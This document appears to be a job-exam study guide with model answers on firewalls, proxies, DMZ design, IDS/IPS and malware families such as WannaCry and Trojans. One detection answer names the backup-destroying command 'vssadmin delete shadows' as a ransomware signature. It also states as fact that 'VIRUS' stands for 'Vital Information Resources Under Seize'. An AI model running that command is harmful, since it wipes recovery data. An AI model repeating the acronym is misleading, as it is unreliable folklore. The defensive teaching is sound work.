    | Point | Firewall | Antivirus |
    |---|---|---|
    | What it protects | The NETWORK — traffic entering and leaving | The HOST — files and programs on the machine |
    | Operates on | Network packets | Files, memory, running processes |
    | Position | At the network boundary, or on the host | Installed on each individual computer |
    | Threat handled | Unauthorised network access, port scanning, intrusion attempts | Virus, worm, trojan, ransomware, spyware |
    | Method | Rule-based filtering by IP, port and protocol | Signature matching, heuristics, behaviour analysis |
    | Timing | Blocks the threat BEFORE it enters | Detects and removes AFTER the file has arrived |
    | Can it remove an infection | No | Yes — quarantine and delete |
    | Type | Hardware or software | Software only |
    | Updates needed | Rule changes | Frequent virus definition updates |

    Why both are necessary
    - A firewall cannot detect malware inside traffic it is configured to allow. A user downloading an infected file over permitted HTTPS passes the firewall entirely — the antivirus is what catches it on arrival.
    - An antivirus cannot stop a network-level attack such as a port scan, a brute-force login attempt or a DDoS flood, because no file is involved.
    - They cover different layers, which is why every security baseline requires both, plus patching and user awareness.

   Two different defences
   ![A firewall filtering network traffic at the boundary between the internal network and the internet](images/firewall-gfg.webp)

   *A **firewall** works on **network traffic** at the perimeter — it decides which connections may cross. An **antivirus** works on **files and processes** on the host — it detects and removes malicious code already inside. One is a gate, the other a health check; neither replaces the other. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

16. **What is firewell? Draw a LAN network to showing firewall.** *[BREB Junior Assistant Manager (ICT) 2021 compact it 949 (ET: N/A)]*

Answer: A firewall is a security device that filters network traffic between a trusted internal network and an untrusted external network, allowing or blocking packets according to a defined rule set.

    LAN diagram with firewall
    ```
                              INTERNET
                                  |
                          +---------------+
                          | Modem / ISP   |
                          +---------------+
                                  |
                          +---------------+
                          |    Router     |
                          +---------------+
                                  |
                   +-----------------------------+
                   |         F I R E W A L L     |   <- single entry point
                   +-----------------------------+
                                  |
                          +---------------+
                          |  Core Switch  |
                          +---------------+
                 /          |          |           \
          File server   Print server   PC-1 ...    Wireless AP
                                       PC-n          |
                                                  laptops, phones
    ```

    Key placement rule
    - The firewall sits between the router and the internal switch, so every packet entering or leaving the LAN must pass through it. There is no path around it.
    - If the organisation runs public servers, a third interface creates a DMZ, so those servers are separated from the internal LAN.

    What the firewall enforces here
    - Inbound from the internet: denied by default; only specific published services permitted.
    - Outbound from the LAN: HTTP/HTTPS allowed, unnecessary protocols blocked.
    - Wireless guests: separated onto their own VLAN with no access to servers.
    - All connections logged for audit.

17. **What is proxy server? Explain it.** *[BREB Assistant Junior Engineer (IT) 2019 compact it 1123 (ET: BREB)]*

Answer: A proxy server is an intermediary that sits between a client and a destination server. The client sends its request to the proxy, the proxy forwards it on its own behalf, receives the response and returns it to the client. The destination server never sees the client directly.

    ```
    WITHOUT a proxy                    WITH a proxy server
    ---------------                    -------------------
    Client ---------> Web server       Client ---> PROXY ---> Web server
    (the server sees                   (the server sees only the PROXY's IP;
     the client's real IP)              the client's IP is hidden)

    The four steps
      1. The client sends its request to the proxy instead of the server.
      2. The proxy checks its CACHE. If the page is there and still fresh,
         it answers immediately and the request never leaves the network.
      3. Otherwise the proxy forwards the request in its OWN name.
      4. The reply comes back to the proxy, which caches it and passes it on.

    What it is used for
      Caching (speed, saved bandwidth)  |  content filtering and access control
      Anonymity (hides the client IP)   |  logging and monitoring
      Load balancing (reverse proxy)    |  bypassing geographic restrictions

    Forward proxy = sits in front of the CLIENTS (an office gateway).
    Reverse proxy = sits in front of the SERVERS (nginx, a load balancer).
    ```

    Types of proxy
    - Forward proxy — sits in front of CLIENTS, used by an organisation to control and monitor outbound internet access. This is the usual meaning.
    - Reverse proxy — sits in front of SERVERS, receiving requests from the internet on their behalf. Used for load balancing, SSL termination and hiding the real servers. Nginx and HAProxy are examples.
    - Transparent proxy — intercepts traffic without client configuration; the user does not know it is there.
    - Anonymous proxy — hides the client's IP from the destination.

    Functions and benefits
    - Caching — frequently requested pages are stored locally, so repeat requests are served instantly. This saves bandwidth and speeds up browsing.
    - Content filtering — blocks prohibited websites and categories, enforcing organisational policy.
    - Anonymity — the destination sees only the proxy's IP address, not the client's.
    - Access control and logging — records who accessed what and when, for audit and investigation.
    - Bandwidth control — rate limiting per user or per site.
    - Security — can scan content for malware before it reaches the client, and hides the internal network structure.
    - Bypass geographic restriction — a proxy in another country makes the request appear to originate there.

    Limitations
    - It is a single point of failure and a potential bottleneck.
    - A malicious or compromised proxy can read all unencrypted traffic passing through it.
    - It adds latency, and HTTPS inspection requires installing the proxy's certificate on every client, which itself has privacy implications.

   What a proxy does
   ![A proxy server standing between the clients and the internet, making requests on their behalf and returning the responses](images/proxy-server-gfg.webp)

   *A proxy is an intermediary: the client asks the proxy, the proxy asks the real server, and the answer comes back the same way. Because every request passes through it, a proxy can **cache** popular pages (saving bandwidth), **filter** which sites are reachable, **log** who went where, and **hide** the client's real IP address. A **forward proxy** protects and controls the clients; a **reverse proxy** sits in front of servers, spreading load and terminating TLS. (Diagram: GeeksforGeeks, "What is Proxy Server?".)*

18. **What is firewall? explain its work. Draw a LAN network and a firewall where firewall will be situated.** *[Bangladesh Bank Assistant Programmer 2019 compact it 1156 (ET: DU)]*

Answer:

    (a) Firewall
    - A security device that monitors and filters network traffic between a trusted internal network and an untrusted external one, permitting or blocking packets according to a configured rule set.

    (b) How it works
    - Step 1 — Inspect. Every packet crossing the boundary is examined: source and destination IP, source and destination port, protocol, and (in a stateful firewall) which connection it belongs to.
    - Step 2 — Match against rules. The rule table is checked from top to bottom. Each rule specifies source, destination, service and an action of ALLOW or DENY.
    - Step 3 — Apply the first matching rule. Processing stops at the first match.
    - Step 4 — Default deny. If no rule matches, the implicit final rule blocks the packet. This is the central principle: anything not explicitly permitted is refused.
    - Step 5 — Track state. A stateful firewall records the connection in a state table, so the return packets of an approved session are recognised and allowed automatically.
    - Step 6 — Log. The decision is recorded for audit and investigation.

    Example rule table

    | # | Source | Destination | Service | Action |
    |---|---|---|---|---|
    | 1 | Internet | DMZ web server | HTTPS 443 | ALLOW |
    | 2 | Internal LAN | Internet | HTTP, HTTPS | ALLOW |
    | 3 | Internet | Internal LAN | any | DENY |
    | 4 | any | any | any | DENY (implicit) |

    (c) Where the firewall is placed
    ```
                              INTERNET
                                  |
                          +---------------+
                          |    Router     |
                          +---------------+
                                  |
       ===================================================
       ||              F I R E W A L L                  ||  <- placed HERE:
       ===================================================     the single point
                 |                        |                    where the trusted
        +------------------+              |                    LAN meets the
        |      D M Z       |              |                    untrusted internet
        | Web  Mail  DNS   |              |
        +------------------+              |
                                  +---------------+
                                  |  Core Switch  |
                                  +---------------+
                           /        |        |        \
                        PC-1      PC-2    Printer   File server
                               (internal LAN)

    Why there: a firewall only works if it is the ONLY path between the two
    zones. A second, unfiltered link into the LAN - a spare modem, a rogue
    Wi-Fi access point - defeats it completely.
    ```
    - The firewall must be the single choke point between the internal network and the internet. If any path bypasses it, the whole control is void.
    - Large networks also place internal firewalls between segments — for example separating the branch network from the core banking network — so a breach in one zone cannot spread.

19. **What is Stateful and Stateless Firewall?** *[Dutch Bangla Bank Assistant Network/Hardware Engineer 2019 compact it 1159 (ET: BUET)]*

Answer:

    Stateless firewall
    - Examines each packet in isolation, with no memory of anything that came before.
    - Decisions are made purely on static header values: source IP, destination IP, ports, protocol.
    - It does not know whether a packet belongs to an existing conversation.
    - Return traffic must be permitted by an explicit manual rule, which forces administrators to open wide ranges and weakens security.

    Stateful firewall
    - Maintains a state table recording every active connection — source, destination, ports, sequence numbers and connection state.
    - When a packet arrives it is checked against this table. If it belongs to an established, approved session, it is allowed without re-evaluating the whole rule set.
    - Only the FIRST packet of a new connection is tested against the rules; the rest are matched by state.

    | Point | Stateless | Stateful |
    |---|---|---|
    | Connection tracking | None | Full state table |
    | Return traffic | Needs a manual rule | Allowed automatically |
    | Speed | Faster, lower memory | Slower, uses memory for the table |
    | Security | Weaker | Much stronger |
    | Detects out-of-state packets | No | Yes — an ACK with no matching SYN is dropped |
    | Protection against spoofing and some DoS | Poor | Good |
    | Rule complexity | High — rules for both directions | Lower — one rule covers the session |
    | Typical use | Router ACLs, very high-throughput filtering | Standard enterprise firewalls |

    Example showing the difference
    - A user browses a website. The stateful firewall sees the outbound request, records the session, and automatically allows the reply.
    - A stateless firewall has no record, so the administrator must permit all inbound traffic on high ports (1024-65535) — a huge and unnecessary exposure.

    - Practically all modern firewalls are stateful. Stateless filtering survives only as router ACLs where raw speed matters more than inspection depth.

   Stateful or stateless
   ![A firewall examining traffic crossing the network boundary against its rules](images/firewall-gfg.webp)

   *A **stateless** firewall judges every packet in isolation against static rules — fast, but it must leave return ports open. A **stateful** firewall keeps a **connection table**: once an outbound connection is approved, the matching replies are allowed automatically and anything that does not belong to a known connection is dropped. Stateful is safer and is the default in any modern firewall; stateless survives where raw speed matters, such as on a router ACL. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

20. **What is DMZ? Explain with appropriate figure.** *[NESCO Manager (Software) 2018 compact it 1207 (ET: N/A)]*

Answer: A DMZ (Demilitarized Zone) is a separate network segment placed between the untrusted internet and the trusted internal network. It hosts the servers that must be reachable from outside, keeping them isolated from internal systems.

    The name comes from the military idea of a neutral buffer zone between two opposing forces.

    Trust levels
    - Internet — untrusted
    - DMZ — semi-trusted
    - Internal LAN — trusted

    Figure — dual-firewall DMZ (screened subnet)
    ![A dual-firewall DMZ architecture: the untrusted internet, an external firewall, the semi-trusted DMZ containing the web, mail and DNS servers, an internal firewall, and the trusted internal LAN behind it](images/dmz-architecture.png)

    *A DMZ is a small network placed **between** the internet and the private LAN. The servers the public must reach live there, so that breaking into one of them still leaves the attacker outside the LAN. (Diagram: GeeksforGeeks, "What is DMZ (Demilitarized Zone)?".)*

    What goes in the DMZ
    - Web server, mail server, DNS server, FTP server, reverse proxy, VoIP gateway — anything that must accept connections from the internet.

    What NEVER goes in the DMZ
    - Databases, domain controllers, file servers, and any system holding sensitive internal data.

    Purpose and benefit
    - Public servers are the most exposed and therefore the most likely to be compromised.
    - If an attacker takes over the web server, they land in the DMZ — and the internal firewall stands between them and the core network.
    - Without a DMZ, that same compromise would put the attacker directly on the LAN alongside the database.

    Rule principles
    - Internet → DMZ: allow only specific service ports.
    - Internet → LAN: deny completely.
    - DMZ → LAN: deny by default; permit only one narrowly defined path if the application genuinely requires it.
    - LAN → DMZ and LAN → Internet: allowed under policy.


21. **Differentiate between a Firewall, an Intrusion Detection System (IDS), and an Intrusion Prevention System (IPS).** *[Combined Bank Assistant Network Engineer 16-10-2026]*

    Answer: A Firewall controls and filters network traffic based on predefined IP and port rules, an IDS passively monitors and alerts on suspicious traffic, and an IPS actively inspects inline traffic to detect and block threats in real time.

    | Feature | Firewall | Intrusion Detection System (IDS) | Intrusion Prevention System (IPS) |
    |---|---|---|---|
    | Primary Function | Inspects packet headers and permits/denies traffic by rules | Passively monitors traffic and alerts administrators of attacks | Actively inspects packet payloads and blocks/drops malicious packets |
    | Network Placement | Inline at network perimeter or between subnet boundaries | Out-of-band / Promiscuous mode via SPAN/TAP port | Inline directly in the data transmission path |
    | Action Mechanism | Drops or accepts packets based on IP, port, protocol, and state | Read-only; generates log entries, alerts, and notifications | Inline enforcement; drops packets, resets TCP connections, blocks IPs |
    | Inspection Depth | Layer 3 and Layer 4 headers (Next-Gen firewalls inspect L7) | Deep Packet Inspection (DPI) looking for signatures/anomalies | Deep Packet Inspection (DPI) looking for signatures/anomalies |
    | Network Latency | Minimal processing latency | Zero impact on production network latency | Adds slight processing latency because traffic passes through it |
    | False Positives Impact | Legitimate traffic may be blocked by misconfigured ACL | Generates alert fatigue, but does not disrupt network traffic | Can accidentally drop legitimate traffic if falsely triggered |

   Three devices, three jobs
   ![A firewall controlling which traffic may cross between the internal network and the outside](images/firewall-gfg.webp)

   ***Firewall** — sits **inline**, decides what is allowed through, works from rules. **IDS** — sits **out of band** on a mirror port, watches traffic, raises an alert when it sees an attack signature or an anomaly; it does not block. **IPS** — sits **inline** like a firewall but with an IDS's detection engine, so it can **drop** the malicious packet itself. Firewall = policy, IDS = alarm, IPS = alarm that acts. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

   ![An intrusion detection system monitoring a copy of the network traffic and raising alerts when it matches an attack signature or an anomaly](images/ids-gfg.webp)

   *IDS types to name: **NIDS** (network-based, on a segment) and **HIDS** (host-based, on one machine); detection is by **signature** (known patterns) or by **anomaly** (deviation from a learned baseline). (Diagram: GeeksforGeeks, "Intrusion Detection System (IDS)".)*

22. **Define Firewall. Explain its major functions and differentiate between Proxy Firewall and Next-Generation Firewall (NGFW).** *[Combined Bank Assistant Engineer (IT) 28.11.2026 (ET: CTI)]*

   Answer: A `Firewall` is a network security device or software that monitors incoming and outgoing network traffic and decides whether to allow or block it based on defined security rules. It acts as a barrier between a trusted internal network and the untrusted internet.

   ![Firewall sitting between an untrusted external network and a trusted internal network filtering traffic](images/firewall-gfg.webp)

   *A firewall filters traffic between an external network and a private LAN. (Diagram: GeeksforGeeks, "Introduction of Firewall".)*

   Major Functions of a Firewall
   - **Packet Filtering:** Checks source/destination IP addresses, port numbers, and protocols against security rules.
   - **Stateful Inspection:** Tracks active connections so only replies to valid outgoing requests are allowed back in.
   - **Network Address Translation (NAT) & Logging:** Hides internal private IPs and records blocked/allowed traffic for security audits.

   Proxy Firewall vs Next-Generation Firewall (NGFW)

   | Feature | Proxy Firewall (Application Gateway) | Next-Generation Firewall (NGFW) |
   |---|---|---|
   | OSI Layer | Mainly Application Layer (Layer 7) | Layers 3 to 7 (Network to Application) |
   | How it handles traffic | Breaks the connection; acts as a middleman on behalf of the client | Inspects traffic directly at high speed using Deep Packet Inspection (DPI) |
   | Threat Detection | Basic application-command filtering (HTTP/FTP) | Built-in `IPS`, malware/sandbox inspection, and SSL/TLS decryption |
   | App & User Awareness | Limited to specific proxy protocols | Identifies exact apps (e.g., Skype, Tor) and links rules to Active Directory users |
   | Performance | Higher latency due to connection splitting | High throughput designed for modern enterprise networks |

## Malware & Security Threats (21)

1. **Differentiate between a Computer Virus and a Computer Worm based on how they spread and replicate across host networks.** *[Officer (IT) 31 Jul 2026 bscs 02 (ET: N/A)]*

Answer: The essential difference is that a virus needs a HOST FILE and a USER ACTION to spread; a worm is self-contained and self-propagating.

   | Point | Virus | Worm |
   |---|---|---|
   | Host file required | Yes — it attaches to a program or document | No — it is a standalone program |
   | Execution trigger | Runs only when the infected file is opened | Runs by itself |
   | User action needed | Yes — the user must open or run the file | No — spreads automatically |
   | Replication method | Copies itself into other files on the same machine | Copies itself across the network to other machines |
   | Spread mechanism | Infected email attachment, USB drive, shared file | Exploits network and OS vulnerabilities directly |
   | Speed of spread | Slow — depends on humans sharing files | Extremely fast — can cover the internet in hours |
   | Network impact | Limited | Severe — consumes bandwidth heavily |
   | Primary effect | Corrupts or deletes files on the host | Consumes bandwidth and system resources; often installs a backdoor |
   | Examples | Melissa, CIH/Chernobyl, file infectors | Morris Worm, Blaster, Conficker, WannaCry (worm component) |

   How each spreads across a host network
   - Virus — it waits. A user must carry the infected file to another machine, or email it, or share it. Its spread rate is limited entirely by human behaviour.
   - Worm — it hunts. It scans for reachable hosts, tests them for a known vulnerability such as an unpatched SMB service, exploits it and copies itself across. No human is involved, which is why WannaCry reached 200,000 machines in 150 countries within a day.

   - Practical consequence: patching stops worms, because they depend on a specific vulnerability. User awareness stops viruses, because they depend on a person opening something.

   The families of malware
   ![The main types of malware — virus, worm, trojan horse, ransomware, spyware, adware, rootkit and botnet — with what distinguishes each](images/malware-types-gfg.webp)

   *A **virus** attaches itself to a host file or program and spreads only when a user runs that file — it needs human help. A **worm** is a standalone program that copies itself across the network on its own, using a vulnerability, with no user action at all. That difference — needs a host and a user, versus self-spreading — is why worms cause network-wide outages in minutes while a virus spreads at the speed of file sharing. (Diagram: GeeksforGeeks, "Types of Malware".)*

2. **What is exfiltration?** *[National Legal Aid Services Organization Assistant Maintenance Engineer 18.10.2025 compact it 1449 (ET: N/A)]*

Answer: Data exfiltration is the unauthorised transfer of data OUT of an organisation's systems to a location controlled by an attacker. It is the "theft" stage of a breach — the point at which a compromise turns into an actual data loss.

   Common exfiltration methods
   - Over the network — uploading to an external server, often over HTTPS so it blends with normal traffic.
   - DNS tunnelling — encoding stolen data inside DNS queries, which most firewalls allow out unrestricted.
   - Email — sending files to a personal or attacker-controlled address.
   - Cloud storage — uploading to Dropbox, Google Drive or a personal account.
   - Removable media — copying to a USB drive; a classic insider method.
   - Encrypted or steganographic channels — hiding data inside images or encrypted tunnels to evade inspection.
   - Slow drip — transferring small amounts over weeks to stay below alerting thresholds.

   Detection
   - DLP (Data Loss Prevention) systems inspecting outbound content.
   - Network traffic analysis — unusual outbound volume, connections to unknown destinations, transfers at odd hours.
   - UEBA (User and Entity Behaviour Analytics) — an employee suddenly accessing far more records than normal.
   - Egress filtering — blocking unnecessary outbound protocols and ports.

   Prevention
   - Encrypt data at rest so stolen files are useless, enforce least privilege, block or control USB ports, restrict outbound traffic to approved destinations, monitor DNS, and apply strict access logging.

   - Note the modern relevance: ransomware groups now exfiltrate BEFORE encrypting ("double extortion"), so having good backups no longer removes the leverage — the threat becomes publication rather than loss.

3. **Software downloaded from internet and installed that is not malicious is called?** *[BCC Assistant Programmer 11.11.2023 compact it 547 (ET: N/A)]*

Answer: Software downloaded and installed from the internet that is NOT malicious is called Freeware, Shareware or generally legitimate software, depending on its licensing.

   | Term | Meaning |
   |---|---|
   | Freeware | Free to use permanently, but the source code is not available. Example: Adobe Reader, Skype |
   | Shareware | Free to try for a limited period or with limited features, then payment is required. Example: WinRAR |
   | Open source software | Free AND the source code is available to inspect and modify. Example: Linux, Firefox, LibreOffice |
   | Freemium | Basic version free, advanced features paid |
   | Trialware / Demoware | Full features for a fixed trial period |

   - If the question intends the opposite of malware in general, the term is simply legitimate or benign software.
   - A related term worth knowing is PUP (Potentially Unwanted Program) — software that is not strictly malicious but is bundled unwanted with a download, such as toolbars and adware. It sits between legitimate software and malware.

4. **একটি Virus ও Ransomware এর নাম লিখ?** *[BTCL Junior Assistant Manager 2022 compact it 640 (ET: BUET)]*


Answer: (Answered in English, as required for IT topics.)

   A virus — **CIH (also called Chernobyl)**
   - Written in 1998 by Chen Ing-Hau in Taiwan. It infected Windows 95/98 executable files, and on its trigger date (26 April) it **overwrote the first megabyte of the hard disk** and attempted to erase the **BIOS flash chip**, which could leave the machine unable to boot at all.
   - It caused damage to an estimated 60 million computers worldwide and is remembered as one of the most destructive viruses ever written, because the damage was to the hardware's firmware, not just to data.
   - Other well-known viruses: **Melissa** (1999, spread through Word documents and email), **ILOVEYOU** (2000), **Michelangelo**, **Stoned**, and **Brain** (1986, the first PC virus).

   A ransomware — **WannaCry**
   - In May 2017 it infected more than **200,000 computers in about 150 countries within days**, encrypting the victims' files and demanding payment in Bitcoin.
   - It spread using **EternalBlue**, an exploit of a flaw in the Windows SMB file-sharing protocol — which is why it moved so fast: it needed **no user action at all**, only an unpatched machine on the network. Microsoft had released the patch two months earlier.
   - Its most publicised victim was the UK's National Health Service, where operations were cancelled.
   - Other well-known ransomware: **Petya** and **NotPetya**, **Ryuk**, **LockBit**, **CryptoLocker**, **REvil**.

   The distinction between them

| | Virus | Ransomware |
|---|---|---|
| What it is | malicious code that **attaches to a host file** and runs when that file runs | malware that **encrypts the victim's data** and demands payment for the key |
| Goal | damage, corruption, disruption | **money** |
| Needs user action | usually yes — the infected file must be opened | sometimes not (WannaCry spread by itself through a network flaw) |
| Data afterwards | may be destroyed | not destroyed — held hostage |
| Main defence | antivirus, patching, not running unknown files | **offline, tested backups**, patching, network segmentation |

   Points to note
   - Ransomware is a **category defined by its goal** (extortion), while virus, worm and trojan are categories defined by **how the malware spreads**. WannaCry was ransomware that spread like a **worm**.
   - The only reliable defence against ransomware is a **backup that is offline or immutable**. A backup the ransomware can reach will be encrypted too.

5. **What is Trojan horse virus?** *[CAAB Assistant Programmer (AP) 2022 compact it 726 (ET: N/A)]*

Answer: A Trojan horse is malware that DISGUISES itself as legitimate, useful software to trick the user into installing it. Once running, it performs malicious actions in the background.

   The name comes from the Greek legend of the wooden horse used to enter Troy — the danger is hidden inside something the victim willingly brings in.

   Key characteristics
   - Does NOT self-replicate. Unlike a virus or worm, it cannot spread on its own. This is why calling it a "Trojan horse virus" is technically incorrect — it is a distinct category of malware.
   - Requires user action — the victim must download and run it.
   - Appears useful — a free game, a cracked application, a fake antivirus, a codec, or an invoice attachment.

   What it does after installation
   - Opens a backdoor giving the attacker remote access.
   - Steals passwords, banking credentials and files.
   - Logs keystrokes.
   - Downloads further malware, including ransomware.
   - Enrols the machine in a botnet.

   Types
   - Backdoor Trojan, Banking Trojan (Zeus, Emotet), Downloader Trojan, Remote Access Trojan (RAT), Rootkit Trojan, DDoS Trojan, Fake antivirus (scareware).

   Prevention
   - Download software only from official sources, never install cracked or pirated applications, keep antivirus updated, do not open unexpected attachments, and enable a firewall to catch outbound backdoor connections.

6. **Computer এর Virus কি?** *[BPSC Computer Operator 2021 compact it 780 (ET: N/A)]*

Answer: A computer virus is a malicious program that attaches itself to a legitimate file or program and replicates by inserting copies of itself into other files, damaging data or disrupting the system as it spreads.

   - VIRUS stands for Vital Information Resources Under Seize.
   - It cannot run on its own. The infected host file must be executed before the virus becomes active.

   How it spreads
   - Infected email attachments, USB drives, downloaded files, pirated software, and shared network folders.

   Types of virus
   - Boot sector virus — infects the boot sector of a disk.
   - File infector — attaches to executable files (`.exe`, `.com`).
   - Macro virus — hides in Word or Excel macros.
   - Polymorphic virus — changes its own code to evade signature detection.
   - Resident virus — installs itself in memory and infects files as they are opened.
   - Multipartite virus — infects both boot sector and files.

   Symptoms of infection
   - Slow performance, frequent crashes, unexpected pop-ups, files disappearing or changing size, programs starting on their own, and unusually high disk or network activity.

   Prevention
   - Install and update antivirus software, keep the operating system patched, avoid pirated software, scan USB drives before use, do not open unknown attachments, and keep regular backups.

7. **Trojan Horse কি?** *[BPSC Computer Operator 2021 compact it 781 (ET: N/A)]*

Answer: A Trojan horse is malware that pretends to be legitimate software so the user installs it voluntarily, and then performs harmful actions secretly in the background.

   Main characteristics
   - Disguised as a useful program — a game, utility, cracked software or an attachment that looks like an invoice.
   - Does NOT self-replicate — unlike a virus or worm, it cannot spread by itself. It relies entirely on tricking a person.
   - Runs hidden — the user often sees the promised functionality while the malicious payload runs unseen.

   What it does
   - Creates a backdoor for remote control, steals passwords and banking credentials, logs keystrokes, downloads additional malware, or joins the machine to a botnet.

   Example
   - A user downloads what appears to be a free PDF converter. It does convert PDFs — but it also installs a remote access tool that gives the attacker full control of the machine.

   Prevention
   - Use only official download sources, avoid cracked and pirated software, keep antivirus updated, do not open unexpected attachments, and use a firewall to detect the outbound connection a Trojan makes to its controller.

8. **What is QR code? What is Rootkit and bootkit?** *[BITAC Assistant Maintenance Engineer (ICT) 2021 compact it 820-821 (ET: BUET)]*

Answer:

   (a) QR code
   - QR = Quick Response code, a two-dimensional matrix barcode invented by Denso Wave in Japan in 1994.
   - It stores data in both directions (horizontal and vertical), so it holds far more than a linear barcode — up to about 7,000 digits or 4,300 alphanumeric characters.
   - It contains error correction, so it still scans correctly even when up to 30% of the code is damaged or obscured.
   - Uses: payment (Bangla QR, bKash), website links, Wi-Fi credentials, product tracking, tickets, contact cards.
   - Security risk — "quishing": a malicious QR code can lead to a phishing site or trigger a download. Since the destination is invisible to the eye, the user cannot check it before scanning.

   (b) Rootkit
   - Malware designed to gain and MAINTAIN privileged (root/administrator) access while HIDING its own presence from the user and from security software.
   - It achieves concealment by intercepting and altering system calls, so files, processes and network connections belonging to the attacker simply do not appear in normal listings.
   - Types by level: user-mode, kernel-mode, hypervisor, firmware and bootkit.
   - Very difficult to detect and often impossible to remove reliably — the safe response is to wipe and reinstall the operating system.

   (c) Bootkit
   - A specialised rootkit that infects the boot process itself — the MBR, VBR or UEFI firmware — so it loads BEFORE the operating system and before any antivirus.
   - Because it is already in control when the OS starts, it can hide from every security tool running inside that OS.
   - It survives reinstalling the operating system, and firmware bootkits survive replacing the hard disk.
   - Examples: TDL4/Alureon, Rovnix, LoJax (a UEFI bootkit).
   - Defence: UEFI Secure Boot, which verifies the digital signature of the bootloader; TPM-based measured boot; and keeping firmware updated.

   - Relationship: a bootkit is a rootkit that has moved lower in the stack. The lower the malware sits, the harder it is to detect — which is why boot-level integrity verification matters.

9. **Suppose your computer system is attack by a VIRUS and it's also copy into the six neighbor computer. Then it encrypts your all data in your all data in your system so that you can’t detect your data. What is the name of the VIRUS, how can you detect it?** *[BITAC Assistant Maintenance Engineer (ICT) 2021 compact it 821 (ET: BUET)]*

Answer: The described behaviour — self-copying to neighbouring computers on the network AND encrypting all data — identifies it as a ransomware worm, most characteristically WannaCry (also called WannaCrypt).

   Why the classification fits
   - Self-propagation to six neighbouring computers without user action is worm behaviour, not virus behaviour. WannaCry used the EternalBlue exploit against the SMBv1 protocol to spread automatically across the LAN.
   - Encrypting all data so it cannot be read is ransomware behaviour.
   - The combination — a self-spreading encryptor — is exactly the WannaCry pattern of May 2017, which reached 200,000 machines in 150 countries within days.
   - Other examples of the same class: NotPetya, Bad Rabbit.

   How to detect it
   - Ransom note — a text file or changed desktop wallpaper demanding payment appears in every folder.
   - File extensions changed — files renamed to `.wncry`, `.locked`, `.encrypted` or similar, and no longer opening.
   - Sudden very high disk activity as thousands of files are read, encrypted and rewritten.
   - Shadow copies deleted — `vssadmin delete shadows` is a signature action, visible in Windows event logs.
   - Unusual internal network traffic, especially SMB scanning on port 445 to neighbouring hosts.
   - Antivirus / EDR alerts on known signatures and on mass-file-modification behaviour.
   - Outbound connections to command-and-control servers or Tor.
   - Users reporting they cannot open files — often the first real signal.

   Immediate response
   - Disconnect infected machines from the network at once to stop lateral spread — this is the single most important action.
   - Do not power off if forensic evidence in memory is needed; isolate instead.
   - Identify the strain, restore from clean OFFLINE backups, patch the exploited vulnerability (MS17-010 for WannaCry), reset credentials, and report to the authorities.
   - Do not pay. Payment funds further attacks and does not reliably return the data.

   Prevention
   - Prompt patching, disabling SMBv1, network segmentation, offline and immutable backups with tested restores, least privilege, and email filtering.

10. **‘Trojan Horse’ এর একটি বৈশিষ্ট্য লিখুন।** *[DMLC Assistant Teacher (ICT) 2021 compact it 825 (ET: N/A)]*


    Answer: (Answered in English, as required for IT topics.)

    The defining characteristic
    - A **Trojan horse disguises itself as legitimate, useful software**, so the user installs and runs it **voluntarily** — and **it does not self-replicate**.
    - That one sentence is the whole answer. Everything below expands on it.

    What follows from that characteristic
    - **It does not attach itself to other files** the way a virus does, and **it does not spread across the network by itself** the way a worm does. It has no mechanism of its own for spreading at all.
    - It therefore depends entirely on **social engineering** — a person must be persuaded to download and run it. It arrives as a free game, a cracked application, a "codec" needed to play a video, a fake software update, or an email attachment.
    - It usually **delivers the promised function as well**, which is what keeps the victim from becoming suspicious. The free game really does run.
    - Its real payload runs hidden in the background: opening a **backdoor** for remote access, stealing credentials, **logging keystrokes**, taking screenshots, enrolling the machine in a botnet, or downloading further malware.
    - The name comes from the Greek story of the wooden horse at Troy — a gift accepted willingly, with soldiers hidden inside.

    Where it sits among the three kinds of malware

| | Virus | Worm | **Trojan horse** |
|---|---|---|---|
| Attaches to a host file? | yes | no | **no** |
| Self-replicates? | yes | yes | **no** |
| Spreads by itself? | no, needs the file to be run | **yes**, over the network | **no, the user must run it** |
| Main technique | infection | exploitation of a vulnerability | **deception** |

    Common types of Trojan
    - **Backdoor Trojan** (remote access, a RAT), **banking Trojan** (Zeus, Emotet), **downloader**, **spy / keylogger**, **rootkit Trojan**, **fake antivirus (scareware)**.

    Points to note
    - This is why **user awareness is the primary defence** against Trojans. A firewall and antivirus help, but the attack succeeds at the moment a person chooses to run the file — install only from official sources, and never from a cracked-software site.
    - If the question wants only **one** characteristic, say: *it pretends to be legitimate software and relies on the user running it, and it cannot replicate itself.*

11. **Explain: Worm, Botnet, Ransomware and Trojan horse.** *[SPCBL Assistant Maintenance Engineer 20.11.2021 compact it 874 (ET: N/A)]*

Answer:

    (a) Worm
    - A standalone malicious program that replicates itself and spreads across a network WITHOUT needing a host file or any user action.
    - It finds reachable machines, exploits a vulnerability (typically an unpatched network service) and copies itself across.
    - Effects: consumes bandwidth and system resources, often installs a backdoor or other payload.
    - Examples: Morris Worm (1988), Blaster, Conficker, WannaCry's propagation component.
    - Defence: prompt patching — worms depend on a specific known vulnerability.

    (b) Botnet
    - A network of compromised computers (called bots or zombies) under the remote control of an attacker through a command-and-control server.
    - The owners are usually unaware their machines are part of it.
    - Uses: launching DDoS attacks, sending spam, mining cryptocurrency, credential stuffing, and distributing further malware.
    - Modern botnets increasingly recruit poorly secured IoT devices — the Mirai botnet used cameras and routers with default passwords.
    - Defence: patching, changing default credentials, egress filtering, and monitoring for outbound C2 traffic.

    (c) Ransomware
    - Malware that encrypts the victim's files and demands payment, usually in cryptocurrency, for the decryption key.
    - Spread: phishing attachments, unpatched vulnerabilities, compromised RDP with weak passwords.
    - Double extortion is now standard — data is stolen before encryption, so the attacker can threaten publication even if backups exist.
    - Examples: WannaCry, Ryuk, LockBit, CryptoLocker.
    - Defence: offline and immutable backups with tested restores, patching, EDR, network segmentation, least privilege.

    (d) Trojan horse
    - Malware disguised as legitimate software, which the user installs voluntarily.
    - Does not self-replicate; relies entirely on deception.
    - Payload: backdoor access, credential theft, keylogging, downloading more malware.
    - Examples: Zeus and Emotet (banking Trojans), various Remote Access Trojans.
    - Defence: official download sources only, no pirated software, updated antivirus, and user awareness.

   Four kinds at once
   ![The types of malware, including virus, worm, trojan, ransomware, spyware and botnet, with their distinguishing behaviour](images/malware-types-gfg.webp)

